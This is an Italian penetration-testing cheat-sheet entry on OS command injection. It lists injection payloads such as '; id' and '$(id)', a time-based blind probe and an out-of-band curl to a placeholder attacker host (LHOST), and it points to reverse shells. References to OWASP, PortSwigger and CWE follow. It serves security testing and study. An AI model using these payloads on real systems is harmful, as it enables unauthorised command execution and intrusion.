# Command Injection

**Falla:** input passato a `system()`/`exec`/shell → esecuzione comandi OS col contesto del web server.

**Sfruttamento:** `; id`, `| id`, `&& id`, `$(id)`, backtick, newline `%0a`. Blind: time-based (`; sleep 5`) o OOB
(`; curl http://LHOST/x` verso listener `catch`). Poi reverse shell (`docs webshells` / quick delivery).

**Varianti:** Direct (output visibile) · Blind time-based · Blind OOB · Argument injection (es. tar/curl flags).

## Riferimenti
- OWASP: https://owasp.org/www-community/attacks/Command_Injection
- OWASP Testing: https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/12-Testing_for_Command_Injection
- HackTricks: https://book.hacktricks.wiki/en/pentesting-web/command-injection.html
- PortSwigger: https://portswigger.net/web-security/os-command-injection
- PayloadsAllTheThings: https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Command%20Injection
- CWE-78: https://cwe.mitre.org/data/definitions/78.html · CAPEC-248: https://capec.mitre.org/data/definitions/248.html
